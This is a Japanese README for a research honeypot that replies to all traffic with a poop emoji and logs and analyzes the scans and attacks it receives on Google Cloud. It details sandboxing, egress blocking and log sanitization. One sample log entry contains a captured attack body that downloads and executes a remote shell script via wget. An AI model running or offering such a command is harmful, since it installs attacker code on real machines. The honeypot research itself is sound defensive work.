# 💩 unko-delivery

どんな通信にも `💩` (4バイト) を返すだけの簡易ハニーポット。

Google Cloud に24時間公開し、誰にも URL を教えていないサーバーに
どんなアクセスが飛んでくるかを観測・集計する検証用リポジトリです。
脆弱性は一切再現せず、こちらから外部へ通信することもありません。
受け取ったデータは記録するだけで、解釈・実行はしません。

```
.
├── server/unko_server.py     # 💩サーバー (標準ライブラリのみ)
├── deploy/                   # GCE への構築・ログ回収・削除スクリプト
├── analysis/                 # ログ集計 → Markdown の表・世界地図
└── tests/                    # サーバー・集計のテスト
```

## 💩サーバー

```sh
python3 server/unko_server.py --port 8080
curl http://localhost:8080/.env   # => 💩
```

- どの HTTP メソッドにも 💩 を返す（HEAD はボディなし）。HTTP 以外の通信にも 💩 を返す
- `--port` は複数指定可（本番は `--port 80 --port 8080`）
- すべての接続を JSON Lines で記録（`--log` 省略時は stdout）

| type | 内容 | 主なフィールド |
|---|---|---|
| `request` | HTTP リクエスト | `method` `path` `host` `ua` `headers`（全ヘッダー） `body`（先頭 8KB） |
| `raw` | HTTP 以外の通信（TLS, SSH, RDP など） | `raw_hex`（先頭 256 バイト） |
| `empty` | 何も送らずに切断 / 無言でタイムアウト | `reason`（`closed` / `timeout`） |
| `start` / `stop` | サーバーの起動・停止 | `ports` |

共通: `ts` `ip` `src_port` `dst_port` `unko`（💩を送ったら 1） `bytes`

```json
{"type": "request", "ts": "2026-12-07T00:03:12.345+00:00", "ip": "203.0.113.5", "src_port": 51234, "dst_port": 80, "method": "POST", "path": "/cgi-bin/luci", "version": "HTTP/1.1", "host": "198.51.100.1", "ua": "Mozilla/5.0 ...", "headers": [["Host", "198.51.100.1"], ["User-Agent", "Mozilla/5.0 ..."], ["Content-Length", "44"]], "status": 200, "unko": 1, "bytes": 4, "body_declared": 44, "body": "cd /tmp; wget http://192.0.2.9/m.sh; sh m.sh", "body_bytes": 44, "body_truncated": false}
{"type": "raw", "ts": "2026-12-07T00:05:01.002+00:00", "ip": "192.0.2.50", "src_port": 40001, "dst_port": 8080, "unko": 1, "bytes": 4, "raw_hex": "160301...", "raw_len": 256}
{"type": "empty", "ts": "2026-12-07T00:06:44.120+00:00", "ip": "192.0.2.51", "src_port": 40002, "dst_port": 80, "unko": 0, "bytes": 0, "reason": "closed"}
```

ログ肥大化対策として、ヘッダー値は 2048 文字、ボディは 8KB、HTTP 以外の通信は先頭 256 バイトで打ち切ります。無通信のまま 10 秒経つと切断します（`--timeout`）。

テスト:

```sh
python3 -m unittest discover -s tests -v
```

## セキュリティ

攻撃を受け止めるためのサーバーなので、「乗っ取られない」「乗っ取られても被害を出さない」「受け取ったデータで自分がやられない」の3層で備えています。

**乗っ取られない**

- 脆弱性を再現しない。受け取ったデータは記録するだけで、解釈・実行・保存先への展開をしない
- 依存ライブラリなし（Python 標準ライブラリのみ）、`python3 -I` で起動
- `Server` ヘッダーから Python のバージョンを隠す

**乗っ取られても被害を出さない**

- VM にサービスアカウントを付けない（Google Cloud の API を一切叩けない）
- **VM からの外向き通信をファイアウォールで全遮断**（踏み台にさせない。マルウェアも落とせない）
- systemd の `DynamicUser` + サンドボックス（読み取り専用ファイルシステム、システムコール制限、`CAP_NET_BIND_SERVICE` 以外の権限なし）
- プロジェクト共通の SSH 鍵を VM に入れない（`block-project-ssh-keys`）
- 24時間で自動停止、25時間で VM ごと停止

**攻撃的なクライアントに潰されない**

| 対策 | 上限（既定） |
|---|---|
| 無通信タイムアウト | 10秒（`--timeout`） |
| 1接続の寿命（slowloris 対策） | 30秒（`--max-conn-seconds`） |
| 同時接続数 | ポートごとに 200（`--max-conns`）。超えた分は `dropped` として記録して切断 |
| ログサイズ | 2GiB（`--max-log-bytes`）。超えたら `log_full` を記録して以降は捨てる |
| 1レコードの大きさ | ヘッダー値 2048 文字、ヘッダー合計 16384 文字、ボディ 8KB |
| メモリ / タスク数 | 256MB / 512（systemd） |

**受け取ったデータで自分がやられない**

- ログは ASCII のみで出力（ESC や C1 制御文字もエスケープ）。`tail` した端末を操作されない
- 集計結果の URL は `hxxp://1.2.3[.]4/` 形式に無害化、攻撃者の文字列はすべてコード表記に入れて Markdown / HTML として解釈させない
- CSV は表計算ソフトで数式として実行されないようにエスケープ
- 集計結果からハニーポット自身の IP を消す（削除後に他の利用者へ再割り当てされうるため）
- 生ログ（`data/`）はコミットしない

## 実験手順

必要なもの: `gcloud`（ログイン済み・課金有効なプロジェクト）、Python 3.11+、[uv](https://docs.astral.sh/uv/)

### 1. 公開

```sh
gcloud config set project <PROJECT_ID>
./deploy/create_vm.sh
```

| 項目 | 設定 |
|---|---|
| マシンタイプ | e2-micro |
| OS | Debian 12（標準永続ディスク 10GB） |
| ゾーン | us-west1-b（無料枠対象リージョン） |
| 開放ポート | tcp:80, 8080（ネットワークタグ付き VM のみ） |
| 実行環境 | サービスアカウントなし、systemd `DynamicUser` + サンドボックス |
| ログ | `/var/log/unko/access.jsonl`、SSH は journald（永続化） |
| 自動停止 | 24時間後に💩サーバーが停止、25時間後に VM も停止 |

設定は環境変数で上書きできます（`deploy/config.sh` 参照）。例: `ZONE=us-central1-a ./deploy/create_vm.sh`

> 自分で外からアクセスすると集計に混ざるので注意（確認は VM 内から `curl 127.0.0.1:8080`）。

途中経過:

```sh
gcloud compute ssh unko-honeypot --zone us-west1-b \
  --command 'sudo wc -l /var/log/unko/access.jsonl; sudo tail -n 5 /var/log/unko/access.jsonl'
```

### 2. 24時間後: 自動停止 → ログ回収と後片付け

放っておいても2段階で止まります。

1. **24時間後**（`OBSERVE_HOURS`）: VM 内の systemd タイマー `unko-stop.timer` が💩サーバーを停止・無効化
2. **25時間後**（`MAX_RUN_DURATION`）: GCE の `--max-run-duration` で VM ごと停止。外部 IP は解放され、ディスク（とログ）は残る

停止した VM は標準ディスク 10GB だけになるので、無料枠内なら課金はほぼ発生しません。

```sh
./deploy/fetch_logs.sh   # → data/access.jsonl, data/ssh.jsonl（VM が停止済みなら一時的に起動して取得し、再び停止）
./deploy/teardown.sh     # VM とファイアウォールルールを削除
```

### 3. 集計

```sh
./analysis/download_geoip.sh   # DB-IP 無料版 (CC BY 4.0) → data/dbip-country-lite.mmdb
uv run --with-requirements analysis/requirements.txt \
  analysis/analyze.py data/access.jsonl \
  --ssh data/ssh.jsonl --geoip data/dbip-country-lite.mmdb
```

`data/out/` に出力されます。

| ファイル | 内容 |
|---|---|
| `summary.md` | 集計結果（下記）。IP は末尾マスク、URL は無害化済み |
| `world_map.png` / `.html` | 💩の配送先（アクセス元 IP の推定地域）の世界地図 |
| `countries.csv` / `paths.csv` | 国別・パス別の全件集計 |
| `payloads.csv` | リクエストボディ別の全件集計（**生データ。URL は無害化されていない**） |

`summary.md` の内容:

- 基本指標（最初のアクセスまでの時間、接続数の内訳、ユニーク IP、国・地域数、💩の配送数）
- 国別ランキング
- 探しているもの（パスのカテゴリ別・パス別）
- 送り込もうとしたもの（POST ボディ、ダウンロードさせようとした URL、ヘッダーに仕込まれた攻撃）
- HTTP 以外の通信（推定プロトコル別）、何も送らずに切断した接続
- SSH ログイン試行（試されたユーザー名、試行の多い IP）
- 繰り返しアクセス、ポート / メソッド / User-Agent / 時間帯別

- 集計期間はサーバー起動から24時間（`--hours` で変更可）
- VM 内部・プライベート IP からの接続と、SSH の自分のログインは自動で除外。自分の IP を外から当てた場合は `--exclude-ip` で除外
- パスの分類ルールは `analysis/analyze.py` の `PATH_RULES`
- `data/` は生の IP アドレスや攻撃ペイロードを含むため `.gitignore` 済み
- 結果を公開するときは、URL を `hxxp://1.2.3[.]4/` のように無害化した形で載せること（`summary.md` は対応済み）
- 推定地域は VPN・プロキシ・クラウド経由の場合、実際の所在地と一致しません

IP Geolocation by [DB-IP](https://db-ip.com)
